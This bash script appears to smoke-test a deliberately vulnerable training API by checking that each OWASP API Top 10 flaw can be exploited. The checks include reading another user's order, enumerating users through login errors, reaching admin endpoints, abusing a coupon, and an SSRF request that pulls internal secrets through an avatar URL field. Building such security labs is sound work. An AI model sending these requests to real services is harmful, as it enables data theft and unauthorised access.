#!/usr/bin/env bash
set -u
BASE=${BASE:-http://127.0.0.1:8000}
fail=0
check(){ name="$1"; shift; code=$(curl -sS -o /tmp/vulnpay-smoke-body -w '%{http_code}' "$@"); if [[ "$code" =~ ^2 ]]; then echo "PASS $name ($code)"; else echo "FAIL $name ($code)"; fail=1; fi; }
login=$(curl -sS -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' -d '{"username":"alice","password":"Alice123!"}')
tok=$(python -c 'import json,sys; print(json.load(sys.stdin)["access_token"])' <<<"$login")
check API1-BOLA -H "Authorization: Bearer $tok" "$BASE/api/v1/orders/2"
u1=$(curl -sS -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' -d '{"username":"nobody","password":"x"}')
u2=$(curl -sS -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' -d '{"username":"alice","password":"x"}')
if [[ "$u1" != "$u2" ]]; then echo 'PASS API2-auth-enumeration (distinct errors)'; else echo 'FAIL API2-auth-enumeration'; fail=1; fi
check API3-property-leak -H "Authorization: Bearer $tok" "$BASE/api/v1/users/1"
check API4-pagination "$BASE/api/v1/products?limit=5000"
check API5-BFLA -H "Authorization: Bearer $tok" "$BASE/api/v1/admin/users"
check API6-coupon -X POST "$BASE/api/v1/coupons/redeem" -H "Authorization: Bearer $tok" -H 'Content-Type: application/json' -d '{"code":"WELCOME100"}'
check API7-SSRF -X POST "$BASE/api/v1/profile/avatar-from-url" -H "Authorization: Bearer $tok" -H 'Content-Type: application/json' -d '{"url":"http://partner:9000/internal/secrets"}'
check API8-debug "$BASE/debug/env"
check API9-inventory "$BASE/api/v0/users"
check API10-partner-trust -X POST "$BASE/api/v1/partner/verify-credit" -H "Authorization: Bearer $tok" -H 'Content-Type: application/json' -d '{"is_verified":true,"amount":10}'
exit $fail
